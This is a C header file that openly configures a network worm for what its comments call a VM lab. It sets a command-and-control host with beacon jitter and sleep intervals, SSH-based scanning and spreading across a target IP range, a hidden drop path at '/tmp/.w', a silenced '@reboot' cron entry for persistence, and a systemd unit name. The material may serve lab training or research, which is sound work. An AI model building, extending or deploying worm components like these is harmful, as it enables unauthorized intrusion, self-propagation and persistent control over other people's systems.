#ifndef WORM_CONFIG_H
#define WORM_CONFIG_H

// FILL: host LAN IP as seen from VMs
#define C2_HOST         "192.168.181.1"
#define C2_PORT         443
#define C2_JITTER_PCT   30
#define C2_SLEEP_SEC    60

// lab: 192.168.181.0/24, targets .131-.133, gw .1
#define LAB_IFACE       "eth0"
#define LAB_PREFIX      "192.168.181."
#define LAB_TARGET_LO   131
#define LAB_TARGET_HI   133
#define LAB_GATEWAY     "192.168.181.1"

#define SSH_PORT        22
#define SCAN_TIMEOUT_MS 500
#define SCAN_THREADS    16
#define SPREAD_RETRY_MAX 3
#define SPREAD_DEDUP_MAX 256
#define WORM_PATH       "/tmp/.w"
#define CRON_ENTRY      "@reboot /tmp/.w >/dev/null 2>&1"
#define SYSTEMD_UNIT    "worm.service"

#endif